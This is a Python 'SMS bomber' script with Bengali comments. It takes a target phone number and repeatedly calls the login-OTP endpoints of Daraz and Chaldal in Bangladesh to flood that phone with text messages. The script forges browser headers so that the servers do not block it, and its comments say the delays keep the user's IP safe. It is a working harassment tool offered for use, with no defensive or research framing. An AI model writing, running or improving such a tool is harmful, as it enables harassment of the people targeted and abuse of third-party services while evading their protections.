import requests
import time
import os

# স্ক্রিন পরিষ্কার করা
os.system('clear')

def banner():
    print("""
    #######################################
    #        BD CUSTOM SMS BOMBER         #
    #     Targeted: Daraz & Others        #
    #######################################
    """)

def start_bombing():
    banner()
    
    # ইউজার ইনপুট
    target = input("Enter Target Number (e.g. 01906xxxxxx): ")
    try:
        amount = int(input("How many SMS to send: "))
    except ValueError:
        print("Invalid amount! Using 5 as default.")
        amount = 5

    # দারাজ এবং অন্যান্য সম্ভাব্য এপিআই কনফিগারেশন
    # আপনার দেওয়া HTML থেকে ডাটা ফরম্যাট সেট করা হয়েছে
    api_list = [
        {
            "name": "Daraz BD",
            "url": "https://member.daraz.com.bd/user/api/send-otp",
            "data": {"phone": target, "country_code": "880", "type": "login"}
        },
        {
            "name": "Chaldal",
            "url": "https://chaldal.com/api/customer/SendLoginOtp",
            "data": {"phoneNumber": target}
        }
    ]

    # হেডার্স যাতে সার্ভার ব্লক না করে
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Mobile Safari/537.36",
        "Content-Type": "application/json",
        "Referer": "https://www.daraz.com.bd/"
    }

    print(f"\nTargeting {target} for {amount} SMS...\n")

    for i in range(amount):
        for api in api_list:
            try:
                # পোস্ট রিকোয়েস্ট পাঠানো
                response = requests.post(api["url"], json=api["data"], headers=headers, timeout=10)
                
                if response.status_code == 200:
                    print(f"[{i+1}] SMS Sent via {api['name']} Success!")
                else:
                    print(f"[{i+1}] Failed via {api['name']} (Status: {response.status_code})")
            
            except Exception as e:
                print(f"[{i+1}] Error connecting to {api['name']}")

        # ২ সেকেন্ড বিরতি যাতে আপনার আইপি সেফ থাকে
        time.sleep(2)

    print("\n--- Process Completed ---")

if __name__ == "__main__":
    start_bombing()
    
